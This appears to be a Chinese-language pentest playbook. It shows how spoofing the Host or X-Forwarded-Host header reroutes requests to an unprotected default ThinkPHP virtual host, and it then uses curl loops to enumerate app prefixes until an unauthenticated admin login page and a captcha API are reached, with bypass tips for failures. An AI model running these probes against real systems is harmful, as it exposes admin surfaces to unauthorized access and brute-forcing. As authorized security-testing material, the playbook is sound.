# Host / X-Forwarded-Host 选路 → 默认虚拟主机未挂鉴权中间件（ThinkPHP 多应用：后台登录页 + 验证码接口未认证可达）

## 适用面
- 前置 nginx/网关按客户端可控的 `Host` 选择虚拟主机；
- 同一 443/IP 上并存多个 vhost，默认 vhost 是另一套工程（本例 ThinkPHP **多应用**），
  且该 vhost **没有**套主站的鉴权中间件；
- 结果是：未认证请求改一个头就从"被拦"变成"进了另一个应用"，再从该应用摸到未公开的后台入口与后台接口。
- 关键经验：默认 vhost 上出现 `controller not exists:app\controller\Xxx` 说明它是 **ThinkPHP 多应用**
  （`app\<模块>\controller\<类>`），业务不在根 app 下，必须按 **URL 前缀**逐应用探测，
  典型前缀：`/admin`、`/api`、`/index`、`/member`、`/home`。本例真实后台是 `app\admin` 挂在 `/admin` 前缀。

## 前置条件
- 无需 token / 登录态 / Cookie。
- SNI 与 URL 保持真实主域名（可用 `--resolve` 指向源站），**只改 Host 头**——否则测到的是 TLS 层而不是选路。
- `curl --http1.1`：HTTP/2 下改 Host 会被对端 `PROTOCOL_ERROR` 拒绝。
- 建议再 `--tls-max 1.2`（TLS1.3 与平台代理组合可能 alert / EOF）。
- 直连出口常在约 20 个请求后被 TLS 层断连（`SSL unexpected eof`），长跑改走代理信道。
- 本机有 HTTP 代理时必须 `--noproxy '*'`，否则代理按 Host 分流会做出假象。

## Step0 基线（证明正常 Host 被鉴权中间件拦）
```bash
T=https://target.example.com
curl -sS -k --http1.1 --tls-max 1.2 -D - -o body0.txt \
  -X POST "$T/Member/info" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data ''
# 期望：HTTP/1.1 403，body {"code":-1,"msg":"请先授权登录"}（38B）
```

## Step1 只改 Host → 落到另一个 vhost
```bash
curl -sS -k --http1.1 --tls-max 1.2 -D - -o body1.txt \
  -X POST "$T/Member/info" \
  -H 'Host: 127.0.0.1' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data ''
# 实测：HTTP/1.1 200，body {"status":404,"msg":"controller not exists:app\\controller\\Member"}（68B）
```
判据：**403 → 200**，且错误文案来自另一套框架（ThinkPHP 的 `controller not exists`），
不是主站的鉴权文案 ⇒ 请求已离开主站中间件链，落到了同 IP 的另一个应用。
注意 `controller not exists` 说明该 vhost 的**根应用**没有这个控制器 —— 这里是"换应用成功"，
**不是"取到数据"**；在多应用工程里它更意味着"业务在某个前缀下"，继续 Step5 探测。

## Step2 未认证泄露隐藏后台入口
```bash
curl -sS -k --http1.1 --tls-max 1.2 -D - \
  -H 'Host: 127.0.0.1' "$T/"
# 实测：200 / 128B
# <script type="text/javascript">top.parent.frames.location.href="https://<ADMIN_HOST>/Login/index.html";</script>
```
判据：正文里出现 script/redirect 形式的后台登录地址 ⇒ 隐藏管理端域名泄露。
（`<ADMIN_HOST>` 是回显出来的真实后台域名；只做记录，不要对授权范围外的域名发请求。）

## Step3 只注 X-Forwarded-Host 同样生效
```bash
curl -sS -k --http1.1 --tls-max 1.2 -D - -o body3.txt \
  -X POST "$T/Member/info" \
  -H 'X-Forwarded-Host: 127.0.0.1' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data ''
# 实测：200 / 66B，{"status":0,"msg":"controller not exists:app\\controller\\Member"}（复现两次一致）
```
说明：前置网关是按 `X-Forwarded-Host` 选 vhost 的，Host 头不必改。

## Step4 收口：主站业务控制器是否在该 vhost 上
```bash
for p in Member/info Member/walletLog Member/index; do
  printf '%-16s ' "$p"
  curl -sS -k --http1.1 --tls-max 1.2 -o /dev/null -w '%{http_code} %{size_download}\n' \
    -X POST "$T/$p" -H 'Host: 127.0.0.1' \
    -H 'Content-Type: application/x-www-form-urlencoded' --data ''
done
```
本例全部返回 `controller not exists` ⇒ 主站业务控制器不在该 vhost。
**别在这里收工**：多应用工程的真实资产在别的前缀下，见 Step5。

## Step5 按应用前缀枚举 → 未认证触达后台登录页与验证码接口（本条核心）
ThinkPHP 多应用：每个 app 有自己的 URL 前缀。先粗扫前缀：
```bash
for p in admin api index member home; do
  printf '%-8s ' "$p"
  curl -sS -k --http1.1 --tls-max 1.2 -o /dev/null \
    -w '%{http_code} %{size_download} %{content_type}\n' \
    -H 'Host: 127.0.0.1' "$T/$p/"
done
```
命中 `/admin` 后拿后台面：
```bash
# 后台登录页（未认证）
curl -sS -k --http1.1 --tls-max 1.2 -D hdr_admin_login.txt -o body_admin_login.html \
  -H 'Host: 127.0.0.1' "$T/admin/Login/index.html"
# 实测：200 / 3650B，Content-Type: text/html; charset=utf-8
#       Set-Cookie: PHPSESSID=...；Access-Control-Allow-Origin: *
#       <title>ACC</title>  base_url = '/admin'
#       axios('https://<ADMIN_HOST>/Login/verify.html')
#       axios.post('https://<ADMIN_HOST>/Login/index.html', this.login)
#       window.location.href = 'https://<ADMIN_HOST>/Index/index.html'

# 后台验证码接口（未认证）
curl -sS -k --http1.1 --tls-max 1.2 -D - \
  -H 'Host: 127.0.0.1' "$T/admin/Login/verify.html"
# 实测：200 / 1979B，Content-Type: application/json
# {"data":{"key":"6af3337779851","img":"data:image/png;base64,iVBORw0KGgo..."},"verify_status":true,"status":200}
```
判据（两条都要）：
1. `/admin/Login/index.html` 返回**完整登录页**而非占位/404：有 `<title>`、`base_url='/admin'`，
   JS 里出现登录提交、验证码、后台首页三处接口路径，并下发 `Set-Cookie: PHPSESSID`；
2. `/admin/Login/verify.html` 返回 `data.key` + `data.img`（base64 图片）的验证码 JSON。
二者成立 ⇒ `app\admin` 真实挂在该默认 vhost 的 `/admin` 前缀下，且登录页与验证码生成不套鉴权。

## Step6 影响上限判定（别越级上报）
```bash
curl -sS -k --http1.1 --tls-max 1.2 -D - \
  -H 'Host: 127.0.0.1' "$T/admin/Index/index.html"
# 实测：200 / 128B，同样重定向回后台登录页
```
判据：dashboard 仍跳登录页 ⇒ 后台登录态鉴权有效，未取到任何仅管理员数据。
此时影响 = 后台登录面/验证码接口未授权暴露（可配合口令爆破、验证码绕过、会话固定等后续测试），
定 **medium**。只有在该 vhost 会话里真正读到管理员数据（订单/用户/资金）才升 high/critical。

## 常见失败原因（假阴性/假阳性）
1. **走了本地 HTTP 代理**：代理按 Host 分流，改 Host 后直接回代理页或主站页 → 加 `--noproxy '*'`，或固定出口。
2. **SNI 也跟着改了**：SNI+URL 固定真实域名，只动 Host。
3. **用 HTTP/2 发包**：改 Host 被对端 `PROTOCOL_ERROR` 拒绝 → 加 `--http1.1`。
4. **网关对 Host 做白名单**：改 Host 直接 400/421 或仍回主站 → 换 `X-Forwarded-Host` / `Forwarded: host=` / `X-Host` 再试。
5. **只在根路径打转**：多应用工程根路径只有几行跳转脚本，真实面在 `/admin`、`/api` 等前缀；
   看到 `controller not exists` 就去枚举前缀，不要判定"该 vhost 无内容"。
6. **`/admin/Login/index.html` 404**：该 vhost 不是 TP 多应用，或后台前缀不同 → 试 `/index.php?g=Admin&m=Login&a=index`、
   `/admin.php`、`/<app>/login` 等变体。
7. **POST 登录接口报 `OpenSSL SSL_read: unexpected eof`**：前置网关 TLS 层断连，不是"接口不存在"，
   换代理信道/降低 TLS 版本重试，或只读 GET 面即可定级。
8. **验证码 JSON 当"进后台"**：拿到 `key`+图片只证明接口未鉴权，未登录成功前不能说打穿。

## 阴性对照（另一条结论，别混进本条）
`X-Forwarded-For` / `X-Real-IP` / `Client-IP` / `True-Client-IP` 这些**来源 IP 类**头
对主站鉴权中间件无效（改来改去仍 403）。只有**选路类**头
（`Host`、`X-Forwarded-Host`，必要时 `Forwarded`）才会切换 vhost。
